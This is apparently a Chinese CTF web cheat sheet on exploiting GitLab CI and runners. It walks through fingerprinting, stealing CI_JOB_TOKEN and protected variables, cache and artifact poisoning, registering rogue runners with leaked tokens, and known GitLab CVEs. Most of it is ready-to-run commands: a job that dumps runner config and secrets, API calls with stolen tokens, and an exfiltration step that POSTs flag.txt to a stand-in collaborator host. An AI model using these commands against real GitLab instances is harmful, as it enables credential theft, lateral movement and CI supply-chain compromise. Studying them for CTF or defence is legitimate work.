---
title: "CTF Web - GitLab CI 与 Runner 利用"
categories: ["web"]
topics:
  - ".gitlab-ci.yml 关键字面与 job 执行顺序"
  - "shell/docker/kubernetes executor 差异与共享 runner 横向"
  - "CI_JOB_TOKEN、受保护变量与环境作用域"
  - "artifact/dotenv 报告与 cache 污染链"
  - "runner 注册令牌与 GitLab API 权限滥用"
signals:
  - "响应头含 x-gitlab-meta 或页面出现 GitLab Community Edition"
  - "环境变量出现 CI_JOB_TOKEN、CI_PROJECT_DIR、CI_SERVER_URL、GITLAB_CI=true"
  - "目标存在 .gitlab-ci.yml 或 /etc/gitlab-runner/config.toml"
  - "存在 gitlab-runner 用户与 /home/gitlab-runner/builds/<runner-token>/0/ 目录"
  - "/users/sign_in 返回含 csrf-token meta 的登录页，Cookie 为 _gitlab_session"
  - "/-/pipelines 或 /-/jobs/<id>/trace 未登录可读"
  - "/api/v4/version 返回 401 且响应头带 x-request-id"
load_when: "目标出现 GitLab 页面、泄露的 .gitlab-ci.yml 或 CI_JOB_TOKEN，需要判断是 CI 配置注入还是 runner 层横向时加载本文"
---

# CTF Web - GitLab CI 与 Runner 利用

> **适用版本**：GitLab CE/EE 13.x–17.x；GitLab Runner 13.x–17.x（shell/docker/docker+machine/kubernetes/ssh executor）；16.x 起注册令牌由 shared registration token 转为 glrt- 认证令牌
> **最后更新**：2026-12-13
> **覆盖**：.gitlab-ci.yml 关键字面、executor 隔离差异、CI_JOB_TOKEN 作用域、受保护变量与环境作用域、artifact/cache 污染、runner 注册与 API 权限
> **参考**：GitLab Docs（CI/CD YAML reference、Runner executors、Predefined variables、CI_JOB_TOKEN）、GitLab API Docs、GitLab Releases

**目录**

- [识别与 Triage](#识别与-triage)
- [核心知识点](#核心知识点)
- [攻击链与解题流程](#攻击链与解题流程)
- [常见变体与绕过](#常见变体与绕过)
- [工具与脚本模板](#工具与脚本模板)
- [易错点与验证](#易错点与验证)
- [进阶方向](#进阶方向)
- [参考来源](#参考来源)

## 识别与 Triage

**判据（看到 X 说明 Y）**

1. 登录页 HTML 含 `data-page="sign_in"`、底部署名 `GitLab Community Edition`，说明是自建 GitLab，版本可直接从 `/help` 或登录页 asset 的 `?v=` 指纹推断。
2. 响应头出现 `x-gitlab-meta`、`x-request-id`、`x-content-type-options` 的组合，说明请求打到了 GitLab Rails 而非前面的 nginx/Workhorse。
3. `/api/v4/version` 返回 `401 {"message":"401 Unauthorized"}`，说明 API 开启且需要 token；若 `404` 则是被前置代理屏蔽或旧版路径差异。
4. 环境里能读到 `CI_JOB_TOKEN`、`CI_PROJECT_DIR`、`GITLAB_CI=true`，说明当前代码就跑在 job 内，可直接读 runner 与本 job 的全部可见变量。
5. 进程用户是 `gitlab-runner` 且 `$HOME` 为 `/home/gitlab-runner`，说明是 shell executor，runner 配置文件与其它项目 build 目录可能同机可读。
6. `hostname` 形如 `runner-<token>-project-<id>-concurrent-0`，说明是 docker executor 的容器，`concurrent` 编号暗示该 runner 上并发着多个 job。
7. 存在 `/.dockerenv` 或 `/proc/1/cgroup` 命中 `docker`/`kubepods`，说明容器化执行；再配合 `KUBERNETES_SERVICE_HOST` 可判定 k8s executor。
8. 仓库根有 `.gitlab-ci.yml`，且 job 里出现 `include: remote`、`image:`、`artifacts:reports:dotenv`，说明配置面可被低权限用户改写，优先看 MR/fork 触发条件。
9. `/-/pipelines` 未登录可见，说明项目是 public/internal，可直接读 job 日志找 token、内网地址、部署脚本。
10. `/-/metrics` 返回 Prometheus 文本，说明监控暴露，可从中读出 runner 数量、job 队列、侧信道时间。

**决策（看到 X → 下一步）**

| 观测 | 下一步动作 |
| --- | --- |
| 有 `.gitlab-ci.yml` 写权限（含 fork MR） | 先判断 `rules` 是否含 `merge_request_event`，决定能否在 MR pipeline 里执行脚本 |
| 只拿到 `CI_JOB_TOKEN` | 用它打 `/api/v4/projects/:id/repository/files/.../raw` 与本项目 artifact，别急着注册 runner |
| 拿到 `GR1348941...` 共享注册令牌 | 直接 `gitlab-runner register` 起 rogue runner，抢占 tag 匹配的 job |
| 进入 shell executor 容器/主机 | 读 `/etc/gitlab-runner/config.toml` 与 `/builds` 相邻项目目录，评估横向 |
| 只看到本地文件包含/SSRF | 把目标转向 `/-/project/:id/...` 与 `include:remote` 的服务器侧请求，而非应用层 |
| 版本落在 16.1–16.7 | 先试密码重置接管（CVE-2023-7028）进 UI，比盲打 CI 更快 |
| 版本 ≤13.10.3 | 先试上传图片触发的 ExifTool 命令注入（CVE-2021-22205），未授权即可 RCE |

**按序补测清单（命中即止）**

1. `curl -sI https://target/-/metrics` 与 `/help`，确认版本与监控暴露，先钉死版本区间。
2. 拉 `.gitlab-ci.yml`，用 YAML 解析器列出每个 job 的 `tags`、`image`、`rules`、`artifacts`、`cache`。
3. Git 历史里 `git log -p -- .gitlab-ci.yml` 找被删掉的部署 job、内网地址、旧 token。
4. 用已泄露凭据试 `GET /api/v4/projects?membership=true`，确认 token 类型（PAT / job token / deploy token）。
5. 若是 job 内，执行 `env | sort` 与 `cat /etc/gitlab-runner/config.toml`，判断能否横向到别的项目。
6. 最后才试版本 CVE（先 `/-/metrics` 或 `assets` 指纹确认 minor 版本），避免在错误版本上浪费时间。

## 核心知识点

### .gitlab-ci.yml 的关键字面与执行顺序

- 顶层键为 `stages`、`variables`、`default`、`include`、`workflow`、`image`、`services`、`cache`、`before_script`/`after_script`；job 级同名键覆盖 `default` 里的值。
- 执行顺序固定 `before_script` → `script` → `after_script`；`after_script` 在**新的 shell** 中执行，不继承 `script` 的 `cd`、变量与退出码，写后门时经常踩这个坑。
- `include` 有 `local`/`remote`/`template`/`project` 四种：`include: remote` 由 GitLab 服务器在创建 pipeline 时发起 HTTP 请求，指向内网就是一个低权限 SSRF 面；`include: project` 以**触发 pipeline 的用户**权限读文件，可跨项目读取。
- `rules:` 与 `only/except` 互斥且 `rules` 优先；`rules: if: $CI_COMMIT_BRANCH == $CI_DEFAULT_BRANCH` 往往是受保护变量能否注入的唯一分界线。
- `image:`/`services:` 在 job 内可任意覆盖，docker executor 下等价于「拉取任意镜像」；`image: name: x` 加 `entrypoint: [""]` 可绕过镜像默认入口。
- `needs:` 让 job 跳过 stage 顺序直接消费上游 artifact；`dependencies: []` 只关掉 artifact 下载，不影响 cache。
- `artifacts:reports:dotenv` 里的键会变成**后续 job 的变量**，这是「无需代码执行也能改下游环境」的入口，常被用来覆盖 `PATH`。
- `environment:name` 决定 environment 作用域变量的注入，`environment:action: stop` 也会真实执行 job。
- `id_tokens:` 定义 OIDC 的 `aud`，配合云厂商 trust policy 换临时凭据；能改 CI 配置就等于能换云角色。
- `workflow:rules` 决定哪些事件能创建 pipeline；`merge_request_event` 与 `push` 两套变量集不同，是绕过守卫的常见缝隙。
- `variables` 的合并是浅合并：job 级同名键整体覆盖顶层，不会深度合并嵌套 map。

```yaml
# 只读探测：确认身份、executor、可见变量与 runner 配置
stages: [probe]
probe:
  stage: probe
  tags: [shared]
  script:
    - id; hostname; uname -a
    - env | grep -E '^(CI_|GITLAB_|AWS_|VAULT_)' | sort > probe.txt
    - ls -la /etc/gitlab-runner/ 2>/dev/null >> probe.txt
    - cat /etc/gitlab-runner/config.toml 2>/dev/null >> probe.txt
    - ls -la /builds 2>/dev/null >> probe.txt
  artifacts:
    when: always
    paths: [probe.txt]
```

### Executor 差异：shell / docker / kubernetes

- **shell**：job 以 `gitlab-runner` 用户在宿主机执行，无任何隔离；`$CI_PROJECT_DIR` 为 `/home/gitlab-runner/builds/<runner-token>/0/<namespace>/<project>`，同 runner 上其它项目就在相邻目录。
- **docker**：每 job 一容器，`/builds` 与 cache 卷挂载；`privileged = true` 时容器内可直接 `mount` 宿主盘或起 `docker run -v /:/host`。
- **docker** 非 privileged：仍可通过共享的 `/builds` 卷读到并发 job 的目录，尤其是 `concurrent` 较大时。
- **docker+machine / docker-autoscaler**：一次性实例降低横向面，但 autoscaler 的云凭据与 SSH key 挂在 runner manager 上，攻 manager 收益更高。
- **kubernetes**：job 是一个 Pod，`service_account` 决定能否打 API Server；`/var/run/secrets/kubernetes.io/serviceaccount/token` 是逃逸起点。
- **ssh**：runner 通过 SSH 到目标机执行，`config.toml` 的 `[[runners.ssh]]` 与 `~/.ssh/id_rsa` 同机，读配置即拿跳板。
- 判定 executor 的组合证据：`/.dockerenv`、`/proc/1/cgroup`、`KUBERNETES_SERVICE_HOST`、`hostname` 命名、`mount` 里的 `/builds` 与 `/cache`。
- `config.toml` 里 `concurrent`、`[[runners]] token`、`environment`、`[runners.docker] volumes` 四个键基本决定横向面大小。

```bash
# 判定 executor 与逃逸面（在 job 的 script 里跑）
cat /proc/1/cgroup; ls -la /.dockerenv 2>/dev/null
[ -n "$KUBERNETES_SERVICE_HOST" ] && echo "k8s executor"
ls -l /var/run/docker.sock 2>/dev/null
mount | grep -E ' /builds | /cache '
getent hosts host.docker.internal || true
```

### CI_JOB_TOKEN 与预定义变量的作用域

- `CI_JOB_TOKEN` 的生命周期等于 job，值是 JWT；克隆形式为 `https://gitlab-ci-token:$CI_JOB_TOKEN@$CI_SERVER_HOST/<group>/<proj>.git`，默认只能读**本项目**。
- 16.x 起有 job token allowlist 与 `ci_job_token_scope`，未列入的项目访问会返回 401/404；17.x 进一步细分权限（仓库读、包仓库等）。
- 可用端点：`GET /api/v4/projects/:id/repository/files/:path/raw?ref=`、`GET /api/v4/projects/:id/jobs`、`GET /api/v4/projects/:id/jobs/artifacts/:ref/download?job=`。
- 预定义变量里最容易误判的是 `CI_COMMIT_BRANCH` 与 `CI_MERGE_REQUEST_SOURCE_BRANCH_NAME`：MR pipeline 里二者分别指向目标分支与 fork 分支，用它做守卫可被同名分支绕过。
- `CI_JOB_JWT` 在 16.5 被 `id_tokens` 取代；老实例上 `CI_JOB_JWT` 可直接换云 STS 凭据。
- `CI_DEPLOY_USER`/`CI_DEPLOY_PASSWORD` 是 deploy token，权限固定为 `read_repository`+`read_registry`，比 job token 更受限。
- `CI_PIPELINE_SOURCE` 取值（`push`/`merge_request_event`/`web`/`schedule`/`trigger`/`parent_pipeline`）决定这一条 pipeline 能用哪些变量。
- token 会在日志里被 mask，但会被 `env` 输出、`docker inspect`、异常堆栈、上传的 artifact 带出，检查 artifact 往往比读日志更快。
- `CI_SERVER_URL` 是判断「GitLab 是否在反代后面、内部域名是什么」的最快字段，SSRF 打内网时直接复用。

```bash
# 用泄露的 CI_JOB_TOKEN 读文件、job 列表与 artifact
TOKEN='<job-token>'; HOST=gitlab.example.com; PID=42
curl -s -H "JOB-TOKEN: $TOKEN" \
  "https://$HOST/api/v4/projects/$PID/repository/files/.gitlab-ci.yml/raw?ref=main"
curl -s -H "JOB-TOKEN: $TOKEN" \
  "https://$HOST/api/v4/projects/$PID/jobs?per_page=100" | jq -r '.[].id'
curl -s -H "JOB-TOKEN: $TOKEN" \
  "https://$HOST/api/v4/projects/$PID/jobs/artifacts/main/download?job=build" -o a.zip
```

### 受保护分支、环境作用域与 variables

- 受保护变量要同时满足三点才注入：ref 是受保护分支/受保护 tag、变量勾选了 protected、job 命中该 ref；缺一就读不到。
- MR pipeline 运行在合成 ref `refs/merge-requests/:iid/head` 上，它**不是**受保护分支，因此 fork 提交的 MR 拿不到受保护变量。
- `environment:name` 的变量只在 job 真正部署到该 environment 时注入；`environment:action: access` 不注入，常被误写成能拿变量的后门。
- 受保护环境（protected environment）额外要求部署 job 的分支也在保护列表里，两层检查叠加。
- 常见错配：用 `CI_COMMIT_REF_NAME` 判分支却忽略它是 MR 合成 ref 名；用 `$CI_COMMIT_BRANCH == "main"` 守卫却允许 `workflow:rules` 之外的触发源。
- `include: project` 的读取权限跟随触发用户，bot/服务账号权限越大，跨项目读取面越大。
- 变量泄漏渠道排序：`artifacts:reports:dotenv` > job 日志 `set -x` > artifact 里的 `.env` > 失败时 `cat` 配置 > 缓存目录。
- 判断是否拿到受保护变量：在 job 里 `env | grep -c FLAG` 与 `curl -s -o /dev/null -w '%{http_code}' $CI_SERVER_URL/-/health` 结合，先确认网络可达再确认变量存在。

### Artifact 与 cache 的污染路径

- artifact 由上游 job 打包，下游 `needs` 时解包到 `$CI_PROJECT_DIR`；旧版 runner 对 `../` 路径校验不严，可写到 `$HOME` 等目录。
- `artifacts:reports:dotenv` 的键值直接成为下游变量，据此覆盖 `PATH`、`GIT_STRATEGY`、部署目标地址，效果等同于配置注入。
- `cache:key` 默认 `default`，**跨分支共享**；只有写成 `key: $CI_COMMIT_REF_SLUG` 才分支隔离，这是 fork 污染主分支 cache 的前提。
- `cache:policy` 为 `pull`/`push`/`pull-push` 时决定谁能写，默认 `pull-push`；MR job 若未限制 policy 就具备写权限。
- 可被 cache 投毒的落点：`node_modules/.bin/*`、`vendor/bin/*`、Python 的 `*.pth`、`__pycache__`、`.pre-commit-hooks`、`Makefile` 依赖的脚本。
- S3/GCS 后端 cache（`cache:s3`）的凭据若在变量中，job 可直接读写整个 bucket，污染面跨项目。
- 验证污染：在目标 job 里 `sha256sum <file>`、`ls -la` 看时间戳、`which <binary>` 看解析路径，三者任一异常即为命中。
- 清洗无效操作：`GIT_STRATEGY: fetch`/`clone` 不会清 cache 与 `/builds` 残留，必须显式 `rm -rf` 或换 `cache:key`。

### Runner 注册令牌与 GitLab API 权限

- 老式 shared registration token 形如 `GR1348941...`，泄露后 `POST /api/v4/runners` 即可注册攻击者 runner，抢走 tag 匹配的 job，顺带拿到全部变量与 `CI_JOB_TOKEN`。
- 16.x 起改用 runner authentication token（`glrt-` 前缀），泄露等价于该 runner 身份，可直接向 `/api/v4/jobs/request` 领 job。
- 注册时控制 `tags` 与 `run_untagged`：把 tag 设成项目常用 tag 就能被调度，`--tag-list shared` 是最省事的写法。
- 具备 `create_runner`（项目 maintainer 或 admin）即可注册；`admin_runners` 才能列出/删除全部 runner。
- 拿到 PAT（`scope=api`）后可读 `GET /api/v4/projects/:id/variables`（maintainer+，value 明文）、`/api/v4/runners/all`、`/api/v4/personal_access_tokens`。
- admin PAT 可 `POST /api/v4/users/:id/impersonation_tokens` 冒充任意用户，随后用 UI 的 Session 直接改项目设置。
- `/api/graphql` 与 REST 的权限模型不完全一致，REST 被 403 的字段在 GraphQL 里可能可读，反之亦然。
- 判定 token 类型：`GET /api/v4/user` 返回 `is_admin` 的是 PAT；返回 401 但 `JOB-TOKEN` 头可用的是 job token；`PRIVATE-TOKEN` 只读 404 的多为 deploy token。

## 攻击链与解题流程

### Step 1：指纹与版本定位

**目的**：确定 GitLab 版本区间、部署形态（自建/反代）、是否存在可读的 public 项目，决定走 CI 配置面还是版本 CVE。

**命令**：`curl -sI https://target/-/metrics | head -20; curl -s https://target/help | grep -oE 'GitLab (Community|Enterprise) Edition' ; curl -s https://target/users/sign_in | grep -oE 'assets/webpack/[a-z0-9.-]+\.js' | head -3`

**失败分支**：`/help` 被反代屏蔽时改用 `/-/metrics` 的 `gitlab_build_info` 或登录页 asset 的 `?v=` 指纹；都拿不到就直接试 `GET /api/v4/version` 与 `GET /api/v4/metadata`，用 401/404 差异判断版本新旧。

### Step 2：找入口——CI 配置写入或凭据泄露

**目的**：拿到能在项目 pipeline 里执行脚本的能力，或拿到一个有效 token。

**命令**：`git log -p --all -- .gitlab-ci.yml | head -200; gitlab-cli() { curl -s -H "PRIVATE-TOKEN: $T" "$@"; }; gitlab-cli https://target/api/v4/projects?membership=true | jq -r '.[] | "\(.id) \(.path_with_namespace)"'`

**失败分支**：无 Git 历史时改看 fork/MR 流程（能否提交 MR 触发 `merge_request_event`）；若项目 public 但不可写，转向 `/-/jobs/<id>/trace` 读历史日志里的 token 与内网地址；再不行则用 `GR1348941` 类注册令牌起 rogue runner。

### Step 3：在 job 内确认身份与变量面

**目的**：确认 executor、当前用户、可见变量与非保护/保护变量的边界，为提权选路线。

**命令**：`id; hostname; cat /etc/gitlab-runner/config.toml 2>/dev/null; env | grep -E '^(CI_|AWS_|VAULT_)' | sed -E 's/(TOKEN|KEY|SECRET)=.*/\1=<redacted>/'`

**失败分支**：容器内读不到 `config.toml` 时改为读 `/builds` 相邻目录与 `/cache`；shell executor 权限不足时用 `find / -name 'config.toml' -path '*runner*' 2>/dev/null`，仍失败则只走变量面（`id_tokens` 换云凭据）。

### Step 4：提权到受保护变量或云凭据

**目的**：从「能跑 job」升级到「能读受保护变量/环境变量/云 STS」，拿到 flag 或部署凭据。

**命令**：`curl -s -H "JOB-TOKEN: $CI_JOB_TOKEN" "https://$CI_SERVER_HOST/api/v4/projects/$CI_PROJECT_ID/variables" | jq -r '.[] | "\(.key)=\(.value)"'; aws sts get-caller-identity 2>/dev/null; env | grep -E 'AWS_(ACCESS_KEY_ID|SESSION_TOKEN)'`

**失败分支**：`/variables` 返回 403 说明 token 权限不够，改走 pipeline schedule/trigger token 触发受保护分支；无云凭据时用 `id_tokens` 自建 OIDC 请求换 STS，或把 artifact/cache 污染推到下游部署 job。

### Step 5：落地与外带

**目的**：把 flag 或持久化能力带出 CI 环境，并避免触发审计。

**命令**：`tar czf /tmp/x.tgz /var/task 2>/dev/null; curl -s -X POST --data-binary @flag.txt https://<collab>/u; printf '%s\n' "$(base64 -w0 flag.txt)" | tee artifact.txt`

**失败分支**：出网被封时改走 GitLab 自身信道：把数据写进 `artifacts:paths` 后从 `/-/jobs/<id>/artifacts/browse` 下载，或 `POST /api/v4/projects/:id/issues` 用 issue 描述外带；两种都失败则写 `/builds` 共享卷等下一个 job 读取。

## 常见变体与绕过

- **fork MR + 共享 cache**：MR pipeline 默认能写 `cache:key: default`，主分支 job 随后恢复；判据是主分支 job 日志里 `Restoring cache` 命中且被替换文件的 `sha256sum` 与仓库版本不符。
- **dotenv 报告覆盖 PATH**：`artifacts:reports:dotenv` 写入 `PATH=/builds/x/bin:$PATH`；判据是下游 job 的 `which curl` 指向 `$CI_PROJECT_DIR`。
- **`include: remote` 的服务器侧 SSRF**：pipeline 创建时 GitLab 去拉远端 YAML；判据是 Collaborator 收到来自 GitLab 服务器 IP 的请求，或 `/-/jobs` 创建失败并回显内网错误。
- **受保护变量绕过（同名分支）**：用与默认分支同名的 fork 分支触发 MR，守卫只比较分支名；判据是 job 里 `env` 出现本不该有的 `*_PROD_*` 变量。
- **shell executor 读 config.toml 起 rogue runner**：`GR1348941` 或 `glrt-` 令牌落盘；判据是 `POST /api/v4/runners` 返回 201 且新 runner 出现在 `/-/settings/ci_cd`。
- **`image:` 指向攻击者 registry**：job 覆盖镜像，entrypoint 里执行恶意脚本；判据是 `docker pull` 记录出现非官方 registry 域名。
- **`after_script` 提权**：`script` 里 `sudo -n true` 失败但 `after_script` 以 runner 用户重跑，绕开一次性清理；判据是 job 日志尾部出现第二次 `$CI_JOB_TOKEN` 读取。
- **artifact 路径穿越**：`artifacts:paths: ['../../home/gitlab-runner/.ssh/authorized_keys']`；判据是后续 SSH 登录成功且 `authorized_keys` 多出一行。
- **trigger token 触发受保护分支**：`POST /api/v4/projects/:id/trigger/pipeline?token=<trigger>&ref=main`；判据是返回 `{"id":<pipeline>}` 且 pipeline 状态为 `created`。
- **environment 作用域泄漏**：`environment: production` 的变量在部署 job 注入，攻击者只改 `environment:name` 指向生产；判据是 job 里出现 `*_PROD_DB_*`。
- **CVE-2023-7028 密码重置接管**：`user[email][]` 传两个地址可把重置链接发到未验证邮箱，接管管理员后进 UI 改 CI 变量；判据是重置邮件到达攻击者邮箱且登录成功。
- **CVE-2023-2825 路径穿越读文件**：上传附件接口的 `../` 未过滤，可读 `/etc/passwd` 与 `gitlab-secrets.json`；判据是响应体出现 `db_key_base:`。

## 工具与脚本模板

- `gitlab-runner register --non-interactive --url https://target --registration-token <T> --executor shell --tag-list shared`：注册 rogue runner，抢占 tag 匹配 job。
- `curl -H "JOB-TOKEN: $CI_JOB_TOKEN" https://target/api/v4/projects/$CI_PROJECT_ID/repository/files/.gitlab-ci.yml/raw?ref=main`：用 job token 读配置文件。
- `curl -H "PRIVATE-TOKEN: $T" 'https://target/api/v4/projects?membership=true&per_page=100' | jq`：枚举可访问项目，判断 token 权限。
- `glab`（GitLab 官方 CLI，`glab auth login --hostname target`）：比 curl 更快地读 MR、pipeline、变量。
- `python-gitlab`（`pip install python-gitlab`）：脚本化调用 API，`gl.projects.get(id).variables.list()` 直接列变量。
- `gitlab-ci-local`（npm 包）：本地跑 `.gitlab-ci.yml`，用来离线验证 `rules` 分支与变量注入条件。
- `gitleaks detect --source . --redact`：在仓库历史里找被删掉的内网地址、token、`.env`。
- `trufflehog git file://./repo --only-verified`：验证 Git 历史里泄露的凭据是否仍有效。
- `nuclei -t http/cves/ -tags gitlab -u https://target`：批量验证版本 CVE（CVE-2021-22205/2023-2825 等模板在官方模板集中）。
- `openssl base64 -d -A` 配合 `jq` 解 `CI_JOB_TOKEN` 的 JWT payload，看 `scope`、`user_id`、`exp`。
- `docker run --rm -v /builds:/b alpine sh -c 'ls -la /b/*/0/'`：以容器视角确认共享卷里可见的其它项目。
- `semgrep --config p/gitlab-ci`（或自定义规则）扫 `.gitlab-ci.yml` 的高危键组合。

```python
# 解析 .gitlab-ci.yml，列出每个 job 的可观测风险面；依赖 PyYAML
import sys, yaml

RISK = {"include", "image", "services", "id_tokens", "trigger", "secrets", "cache", "artifacts"}
doc = yaml.safe_load(open(sys.argv[1], encoding="utf-8")) or {}
for job, cfg in doc.items():
    if job in ("stages", "variables", "default", "workflow") or not isinstance(cfg, dict):
        continue
    print(f"[job] {job}")
    print(f"  tags      = {cfg.get('tags')}")
    print(f"  image     = {cfg.get('image')}")
    print(f"  rules     = {[r.get('if') for r in cfg.get('rules', []) if isinstance(r, dict)]}")
    print(f"  risk keys = {sorted(RISK & set(cfg))}")
    if cfg.get("artifacts", {}).get("reports"):
        print(f"  reports   = {list(cfg['artifacts']['reports'])}")
```

## 易错点与验证

| 现象 | 原因 | 对策 |
| --- | --- | --- |
| MR pipeline 里读不到受保护变量 | 合成 ref `refs/merge-requests/:iid/head` 不是受保护分支 | 改用 `workflow:rules` 允许的 push 或 trigger 事件，并确认 ref 命中保护规则 |
| `env` 里看不到 `CI_JOB_TOKEN` | 变量被 job 级 `variables` 覆盖为空串，或 runner 配置 `environment` 覆写 | 用 `printenv | grep -i job` 复核，检查 `default:variables` 与 runner 的 `environment` |
| 注册 runner 成功但领不到 job | tag 不匹配、`run_untagged=false`，或项目有专用 runner 且 `shared=false` | 把 tag 设成 job 的 `tags`，加 `--run-untagged`，并确认 runner 在项目里启用 |
| artifact 下载 404 | 用了 `needs` 而未声明 `artifacts`，或 ref 名不是分支（如 tag 需 URL 编码） | `GET /api/v4/projects/:id/jobs/:job_id/artifacts` 直取单个 job 的产物 |
| `include: remote` 不报错但 YAML 未生效 | 返回内容不是合法 YAML 时 GitLab 只告警；或 remote 要求 `Content-Type: text/plain` | 用 `curl -i` 看 GitLab 抓取时的响应头，必要时用 raw.githubusercontent 等纯文本源 |
| cache 污染后主分支没命中原文件 | `cache:key` 带了 `$CI_COMMIT_REF_SLUG`，或 pipeline 在另一台 runner | 改用 `key: default` 并确认 `tags` 与目标 job 一致，检查 `Restoring cache` 行 |
| job token 打别的项目 401 | 16.x 起 job token 有 allowlist/scope 限制 | 先打本项目，再试 allowlist 内项目；不要用 job token 期望 admin 行为 |
| `after_script` 里变量全空 | 新 shell 且不继承 `script` 环境 | 在 `after_script` 里重新 export 或改在 `script` 结尾落盘 |

**验证（满足才算）**

1. 验证版本：`/-/metrics` 的 `gitlab_build_info{version="..."}` 与登录页 asset 指纹一致，才算版本确认；仅靠页面文案不算。
2. 验证 CI 执行权：能提交并看到自己写的 job 出现在 `/-/pipelines` 且 `/-/jobs/<id>/trace` 有回显，才算拿到执行面。
3. 验证受保护变量：job 内 `env` 出现的键与 `/-/settings/ci_cd` 中勾选 protected 的键一一对应，才算越权成功。
4. 验证 runner 横向：能在 rogue runner 的 job 日志里看到**别的项目**的 `CI_PROJECT_PATH`，才算横向成功。
5. 验证 cache 污染：主分支 job 的 `sha256sum` 等于你写入的版本且执行了你的脚本，才算投毒生效。
6. 验证外带：Collaborator/DNS 侧收到含 flag 内容的请求体，或 artifact 下载解压后含目标字符串，才算闭环。

## 进阶方向

- 对比 15.x/16.x/17.x 的 job token 权限模型：构造同一个 token 分别打 `/repository/files`、`/packages`、`/jobs`，画出权限差表，验证 allowlist 的真实边界。
- 研究 docker executor 非 privileged 下的共享卷逃逸：在 `concurrent>1` 的 runner 上并发两个项目，测 `/builds` 与 `/cache` 的可写交叉，确认是否存在目录穿越写。
- 验证 `id_tokens` 的 OIDC 信任配置：用自建 IdP 伪造 `aud`/`sub`，看哪些云厂商 trust policy 只校验 `aud` 而忽略 `sub` 前缀。
- 复现 artifact 路径穿越在 runner 13/14/15 的差异：同一份 `artifacts:paths` 在三个版本上观察解包落点，定位校验加入的版本点。
- 研究 GraphQL 与 REST 的权限偏差：对同一 project 逐字段比对，列出只在 GraphQL 可读的字段（如 `runners`、`ciVariables`）。
- 分析 `/-/metrics` 的侧信道：用 job 计数与队列长度推断其它租户的活动时间窗，评估共享 runner 的时序泄漏。
- 追踪 CVE-2023-7028 的补丁 diff：对比 16.7.2 前后 `PasswordsController` 的 email 参数处理，构造仍能多收件人的边界输入。
- 探索 protected environment 与 deployment approval 的绕过：用 `environment:action: stop` 或 `when: manual` 触发审批前执行。

## 参考来源

- GitLab Docs，CI/CD YAML reference：<https://docs.gitlab.com/ee/ci/yaml/>（访问于 2026-12-13）
- GitLab Docs，Runner executors：<https://docs.gitlab.com/runner/executors/>（访问于 2026-12-13）
- GitLab Docs，Predefined CI/CD variables：<https://docs.gitlab.com/ee/ci/variables/predefined_variables.html>（访问于 2026-12-13）
- GitLab Docs，CI_JOB_TOKEN：<https://docs.gitlab.com/ee/ci/jobs/ci_job_token.html>（访问于 2026-12-13）
- GitLab Docs，Protected branches：<https://docs.gitlab.com/ee/user/project/protected_branches.html>（访问于 2026-12-13）
- GitLab Docs，Runner advanced configuration（config.toml）：<https://docs.gitlab.com/runner/configuration/advanced-configuration.html>（访问于 2026-12-13）
- GitLab API Docs：<https://docs.gitlab.com/ee/api/>（访问于 2026-12-13）
- GitLab Releases（版本与安全公告索引）：<https://about.gitlab.com/releases/>（访问于 2026-12-13）
- GitLab 源码仓库（CI 与 runner 实现）：<https://gitlab.com/gitlab-org/gitlab>（访问于 2026-12-13）
